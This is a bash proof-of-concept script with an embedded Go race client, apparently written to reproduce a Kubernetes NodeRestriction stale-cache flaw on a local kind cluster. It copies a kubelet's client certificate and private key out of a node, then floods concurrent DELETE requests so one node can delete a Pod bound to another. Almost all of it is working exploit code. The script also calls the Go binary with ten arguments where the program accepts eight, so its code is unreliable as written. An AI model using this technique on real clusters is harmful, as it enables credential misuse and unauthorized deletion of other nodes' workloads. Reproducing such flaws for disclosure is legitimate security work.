#!/usr/bin/env bash
set -Eeuo pipefail

: "${K8S_VERSION:?K8S_VERSION must be set}"
: "${NODE_IMAGE:?NODE_IMAGE must be set}"

CLUSTER_NAME="node-delete-stale-pod"
NAMESPACE="node-delete-race-poc"
WORK_DIR="${RUNNER_TEMP:-/tmp}/node-delete-race"
mkdir -p "$WORK_DIR"
ADMIN_KUBECONFIG="$WORK_DIR/admin.kubeconfig"
NODE_CLIENT_PEM="$WORK_DIR/node-client.pem"
NODE_CERT="$WORK_DIR/node-client.crt"
NODE_KEY="$WORK_DIR/node-client.key"
NODE_KUBECONFIG="$WORK_DIR/node.kubeconfig"
CA_FILE="$WORK_DIR/ca.crt"
RESULTS_FILE="$WORK_DIR/delete-results.csv"
OLD_DELETED_MARKER="$WORK_DIR/old-deleted"
RACE_LOG="$WORK_DIR/race.log"

cleanup() {
  if [[ "${KEEP_CLUSTER:-0}" != "1" ]]; then
    kind delete cluster --name "$CLUSTER_NAME" >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT

cat > "$WORK_DIR/kind.yaml" <<EOF
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
- role: control-plane
- role: worker
- role: worker
EOF

echo "[INFO] Create Kubernetes $K8S_VERSION cluster"
kind create cluster --name "$CLUSTER_NAME" --image "$NODE_IMAGE" --config "$WORK_DIR/kind.yaml" --wait 180s
kind export kubeconfig --name "$CLUSTER_NAME" --kubeconfig "$ADMIN_KUBECONFIG"
export KUBECONFIG="$ADMIN_KUBECONFIG"

kubectl version --output=yaml
kubectl wait --for=condition=Ready node --all --timeout=180s

mapfile -t WORKERS < <(kubectl get nodes -o json | jq -r '.items[].metadata.name | select(contains("worker"))' | sort)
if [[ "${#WORKERS[@]}" -ne 2 ]]; then
  echo "[FAIL] Expected two worker nodes"
  kubectl get nodes -o wide
  exit 1
fi
NODE_A="${WORKERS[0]}"
NODE_B="${WORKERS[1]}"
echo "[INFO] Node A (attacker kubelet): $NODE_A"
echo "[INFO] Node B (replacement Pod): $NODE_B"

# Extract the real kubelet client certificate from Node A. A kubelet is allowed
# to DELETE Pods by the Node authorizer; NodeRestriction must ensure that the
# Pod is still bound to that same Node when the deletion is committed.
docker cp "$CLUSTER_NAME-$NODE_A:/var/lib/kubelet/pki/kubelet-client-current.pem" "$NODE_CLIENT_PEM"
awk '/-----BEGIN CERTIFICATE-----/{copy=1} copy{print} /-----END CERTIFICATE-----/{exit}' "$NODE_CLIENT_PEM" > "$NODE_CERT"
awk '/-----BEGIN .*PRIVATE KEY-----/{copy=1} copy{print} /-----END .*PRIVATE KEY-----/{if(copy) exit}' "$NODE_CLIENT_PEM" > "$NODE_KEY"
if ! grep -q "BEGIN CERTIFICATE" "$NODE_CERT" || ! grep -q "PRIVATE KEY" "$NODE_KEY"; then
  echo "[FAIL] Could not extract kubelet client certificate and private key"
  openssl x509 -in "$NODE_CLIENT_PEM" -noout -subject || true
  exit 1
fi
SUBJECT="$(openssl x509 -in "$NODE_CERT" -noout -subject)"
echo "[INFO] Kubelet certificate subject: $SUBJECT"
if ! grep -Fq "system:node:$NODE_A" <<<"$SUBJECT"; then
  echo "[FAIL] Extracted certificate does not belong to Node A"
  exit 1
fi

SERVER="$(kubectl config view --minify -o jsonpath='{.clusters[0].cluster.server}')"
CA_DATA="$(kubectl config view --raw --minify -o jsonpath='{.clusters[0].cluster.certificate-authority-data}')"
printf '%s' "$CA_DATA" | base64 -d > "$CA_FILE"
cat > "$NODE_KUBECONFIG" <<EOF
apiVersion: v1
kind: Config
clusters:
- name: kind
  cluster:
    server: $SERVER
    certificate-authority-data: $CA_DATA
users:
- name: node-a
  user:
    client-certificate-data: $(base64 -w0 "$NODE_CERT")
    client-key-data: $(base64 -w0 "$NODE_KEY")
contexts:
- name: node-a
  context:
    cluster: kind
    user: node-a
current-context: node-a
EOF
chmod 600 "$NODE_KUBECONFIG"

kubectl create namespace "$NAMESPACE"
cat > "$WORK_DIR/race-delete.go" <<'EOF'
package main

import (
	"bytes"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strconv"
	"sync"
	"sync/atomic"
	"time"
)

type statusResponse struct {
	Status  string `json:"status"`
	Reason  string `json:"reason"`
	Message string `json:"message"`
	Details struct {
		UID string `json:"uid"`
	} `json:"details"`
}

type deleteOptions struct {
	APIVersion         string `json:"apiVersion"`
	Kind               string `json:"kind"`
	GracePeriodSeconds int64  `json:"gracePeriodSeconds"`
}

func mustRead(path string) []byte {
	b, err := os.ReadFile(path)
	if err != nil {
		panic(err)
	}
	return b
}

func main() {
	if len(os.Args) != 9 {
		fmt.Fprintln(os.Stderr, "usage: race-delete <server> <ca.pem> <kubelet-client.pem> <namespace> <pod> <old-uid> <duration-seconds> <workers>")
		os.Exit(2)
	}
	server, caPath, clientPath := os.Args[1], os.Args[2], os.Args[3]
	namespace, podName, oldUID := os.Args[4], os.Args[5], os.Args[6]
	durationSeconds, _ := strconv.Atoi(os.Args[7])
	workers, _ := strconv.Atoi(os.Args[8])

	pair, err := tls.X509KeyPair(mustRead(clientPath), mustRead(clientPath))
	if err != nil {
		fmt.Fprintf(os.Stderr, "load combined kubelet client PEM: %v\n", err)
		os.Exit(2)
	}
	caPool := x509.NewCertPool()
	if !caPool.AppendCertsFromPEM(mustRead(caPath)) {
		fmt.Fprintln(os.Stderr, "failed to load cluster CA")
		os.Exit(2)
	}
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{
			RootCAs:      caPool,
			Certificates: []tls.Certificate{pair},
			MinVersion:   tls.VersionTLS12,
		},
		MaxIdleConns:        workers * 2,
		MaxIdleConnsPerHost: workers * 2,
		IdleConnTimeout:     10 * time.Second,
	}
	client := &http.Client{Transport: transport, Timeout: 3 * time.Second}
	body, _ := json.Marshal(deleteOptions{APIVersion: "v1", Kind: "DeleteOptions", GracePeriodSeconds: 0})
	url := fmt.Sprintf("%s/api/v1/namespaces/%s/pods/%s", server, namespace, podName)
	deadline := time.Now().Add(time.Duration(durationSeconds) * time.Second)

	var count200, count403, count404, count429, countOther, countErrors atomic.Int64
	var outputMu sync.Mutex
	var wg sync.WaitGroup

	for w := 0; w < workers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for time.Now().Before(deadline) {
				req, err := http.NewRequest(http.MethodDelete, url, bytes.NewReader(body))
				if err != nil {
					countErrors.Add(1)
					continue
				}
				req.Header.Set("Content-Type", "application/json")
				resp, err := client.Do(req)
				if err != nil {
					countErrors.Add(1)
					continue
				}
				raw, _ := io.ReadAll(resp.Body)
				resp.Body.Close()

				switch resp.StatusCode {
				case http.StatusOK, http.StatusAccepted:
					count200.Add(1)
					var result statusResponse
					_ = json.Unmarshal(raw, &result)
					outputMu.Lock()
					f, openErr := os.OpenFile(os.Getenv("RESULTS_FILE"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0600)
					if openErr == nil {
						_, _ = fmt.Fprintf(f, "%s,%d,%s,%s\n", time.Now().Format(time.RFC3339Nano), resp.StatusCode, result.Details.UID, result.Message)
						_ = f.Close()
					}
					if result.Details.UID == oldUID {
						_ = os.WriteFile(os.Getenv("OLD_DELETED_MARKER"), []byte("old Pod deletion observed\n"), 0600)
					}
					outputMu.Unlock()
				case http.StatusForbidden:
					count403.Add(1)
				case http.StatusNotFound:
					count404.Add(1)
				case http.StatusTooManyRequests:
					count429.Add(1)
				default:
					countOther.Add(1)
				}
			}
		}()
	}
	wg.Wait()
	transport.CloseIdleConnections()
	fmt.Printf("[RACE] HTTP 200/202=%d 403=%d 404=%d 429=%d other=%d errors=%d\n",
		count200.Load(), count403.Load(), count404.Load(), count429.Load(), countOther.Load(), countErrors.Load())
}

EOF
(
  cd "$WORK_DIR"
  GO111MODULE=off go build -o race-delete race-delete.go
)

# A pod on Node A is intentionally created first so Node A can legitimately
# delete it and knows its stable namespace/name.
run_attempt() {
  local index="$1"
  local pod_name="same-name-$index"
  local old_yaml="$WORK_DIR/old-$index.yaml"
  local new_yaml="$WORK_DIR/new-$index.yaml"
  local new_json="$WORK_DIR/new-$index.json"
  local old_json="$WORK_DIR/old-$index.json"
  local old_uid new_uid
  rm -f "$OLD_DELETED_MARKER" "$RESULTS_FILE" "$RACE_LOG"

  cat > "$old_yaml" <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: $pod_name
  namespace: $NAMESPACE
spec:
  nodeName: $NODE_A
  restartPolicy: Always
  terminationGracePeriodSeconds: 30
  containers:
  - name: sleeper
    image: registry.k8s.io/pause:3.10
    imagePullPolicy: IfNotPresent
EOF
  cat > "$new_yaml" <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: $pod_name
  namespace: $NAMESPACE
spec:
  nodeName: $NODE_B
  restartPolicy: Always
  terminationGracePeriodSeconds: 30
  containers:
  - name: sleeper
    image: registry.k8s.io/pause:3.10
    imagePullPolicy: IfNotPresent
EOF

  kubectl create -f "$old_yaml" -o json > "$old_json"
  old_uid="$(jq -er '.metadata.uid' "$old_json")"
  kubectl -n "$NAMESPACE" wait --for=condition=Ready "pod/$pod_name" --timeout=120s

  # Control: Node A can GET the old Pod because it is genuinely assigned to A.
  kubectl --kubeconfig="$NODE_KUBECONFIG" -n "$NAMESPACE" get pod "$pod_name" -o json >/dev/null

  echo "[INFO] Attempt $index: old Pod $pod_name UID=$old_uid on $NODE_A"
  echo "[INFO] Start concurrent DELETEs using Node A's real kubelet certificate"
  RESULTS_FILE="$RESULTS_FILE" OLD_DELETED_MARKER="$OLD_DELETED_MARKER" \
    "$WORK_DIR/race-delete" "$SERVER" "$CA_FILE" "$NODE_CLIENT_PEM" \
    "$NODE_CERT" "$NODE_KEY" "$NAMESPACE" "$pod_name" "$old_uid" 5 64 > "$RACE_LOG" 2>&1 &
  local race_pid=$!

  # Wait only for Node A to delete the old Pod. The same-name replacement is
  # created immediately while NodeRestriction's Pod informer may still hold
  # the old Node-A object. The attacker keeps issuing DELETE requests.
  local old_deleted=0
  for _ in $(seq 1 400); do
    if [[ -f "$OLD_DELETED_MARKER" ]]; then
      old_deleted=1
      break
    fi
    sleep 0.005
  done
  if [[ "$old_deleted" -ne 1 ]]; then
    echo "[INFO] Race client did not delete the old Pod during this attempt"
    wait "$race_pid" || true
    cat "$RACE_LOG"
    return 1
  fi

  # Create the new Pod with the same namespace/name but on the other worker.
  # Retry only while the old Pod deletion has not become visible in storage.
  local created=0
  for _ in $(seq 1 100); do
    if kubectl create -f "$new_yaml" -o json > "$new_json" 2>"$WORK_DIR/create.err"; then
      created=1
      break
    fi
    sleep 0.005
  done
  if [[ "$created" -ne 1 ]]; then
    echo "[FAIL] Could not create replacement Pod on Node B"
    cat "$WORK_DIR/create.err"
    kill "$race_pid" 2>/dev/null || true
    wait "$race_pid" || true
    return 1
  fi
  new_uid="$(jq -er '.metadata.uid' "$new_json")"
  echo "[INFO] Replacement Pod $pod_name UID=$new_uid on $NODE_B"

  wait "$race_pid" || true
  cat "$RACE_LOG"
  if [[ -f "$RESULTS_FILE" ]] && awk -F, -v uid="$new_uid" '$3 == uid {found=1} END{exit !found}' "$RESULTS_FILE"; then
    echo "[PROOF] Node A deleted replacement Pod UID=$new_uid assigned to Node B=$NODE_B"
    return 0
  fi

  # Give informers time to converge, then verify the non-racy control is denied.
  sleep 1
  if kubectl --kubeconfig="$NODE_KUBECONFIG" -n "$NAMESPACE" delete pod "$pod_name" --grace-period=0 --wait=false >"$WORK_DIR/negative.out" 2>&1; then
    echo "[WARN] Node A DELETE still succeeded after cache convergence; inspect response"
    cat "$WORK_DIR/negative.out"
    return 1
  fi
  if ! grep -Eqi 'forbidden|403|can only delete pods' "$WORK_DIR/negative.out"; then
    echo "[WARN] Negative control failed for an unexpected reason"
    cat "$WORK_DIR/negative.out"
  else
    echo "[PASS] After cache convergence, Node A cannot delete the replacement Pod on Node B"
  fi
  kubectl -n "$NAMESPACE" delete pod "$pod_name" --grace-period=0 --wait=true >/dev/null 2>&1 || true
  return 1
}

for attempt in $(seq 1 12); do
  if run_attempt "$attempt"; then
    echo "[RESULT] Stale NodeRestriction Pod lister authorized cross-node deletion on Kubernetes $K8S_VERSION"
    exit 0
  fi
done

echo "[NO-REPRO] No stale-cache window was hit in 12 concurrent attempts on Kubernetes $K8S_VERSION"
exit 1
